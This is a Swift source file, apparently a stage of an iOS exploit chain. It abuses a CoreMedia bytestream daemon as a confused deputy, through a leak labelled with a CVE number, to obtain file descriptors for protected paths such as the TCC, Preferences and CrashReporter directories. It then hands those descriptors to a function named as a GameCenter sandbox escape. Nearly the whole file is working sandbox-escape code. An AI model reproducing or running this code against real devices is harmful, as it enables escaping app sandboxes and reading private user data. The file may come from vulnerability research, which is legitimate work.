//
//  P190Deputy.swift — the X-sandbox stage of p190: the CoreMedia bytestream
//  deputy vend oracle over the same targets the census stage used.
//
//  Reuses FdLeak (cm.fdleak, CVE-2026-112706) verbatim: same handshake, same
//  'Curl' message, same error law (-12203 = the daemon was DENIED, -17913 =
//  path does not exist). What is new here is only the target list and the
//  cross-check with the direct-open errno printed by the ObjC stage.
//

import Foundation

enum P190Deputy {

    static let targets: [(String, String)] = [
        ("SystemVersion.plist (control)", "/System/Library/CoreServices/SystemVersion.plist"),
        ("aned binary (control)", "/usr/libexec/aned"),
        ("CrashReporter dir", "/var/mobile/Library/Logs/CrashReporter"),
        ("Panics dir", "/private/var/db/Panics"),
        ("Preferences dir", "/var/mobile/Library/Preferences"),
        ("TCC dir", "/private/var/mobile/Library/TCC"),
    ]

    static func log() -> String {
        var lines: [String] = []
        lines.append("--- STAGE X: CoreMedia bytestream deputy (cm.fdleak law) ---")

        guard let session = FdLeak.Session() else {
            lines.append("deputy: session could not be created (symbols or XPC refused)")
            return lines.joined(separator: "\n")
        }
        defer { session.shutdown() }
        if !session.established {
            lines.append("deputy: handshake did not establish — reply types: "
                         + session.replyTypes.joined(separator: ", "))
            return lines.joined(separator: "\n")
        }

        for (label, path) in targets {
            let vend = session.vend(path)
            if vend.ok, vend.fd >= 0 {
                let kind = vend.isDirectory ? "DIR" : "FILE"
                lines.append("DEPUTY-OK [\(kind)] \(path) — \(vend.size) B uid=\(vend.uid) (\(label))")
                // stage F: the fd handoff — p022GC tries the 536 file-backed
                // registration with this deputy fd (the H2 question with a
                // backing file the app itself could not open)
                lines.append(P022GC_GameCenter_Sandbox_Escape.registerForeignFd(vend.fd))
                close(vend.fd)
            } else {
                // the error law: -12203 daemon denied, -17913 does not exist
                lines.append("deputy: \(path) -> \(vend.note.isEmpty ? "?" : vend.note)")
            }
        }
        lines.append("deputy law: -12203 = the DEPUTY itself is refused (entitlement wall), "
                     + "-17913 = the path does not exist on this build. Neither is a sandbox fact.")
        return lines.joined(separator: "\n")
    }
}
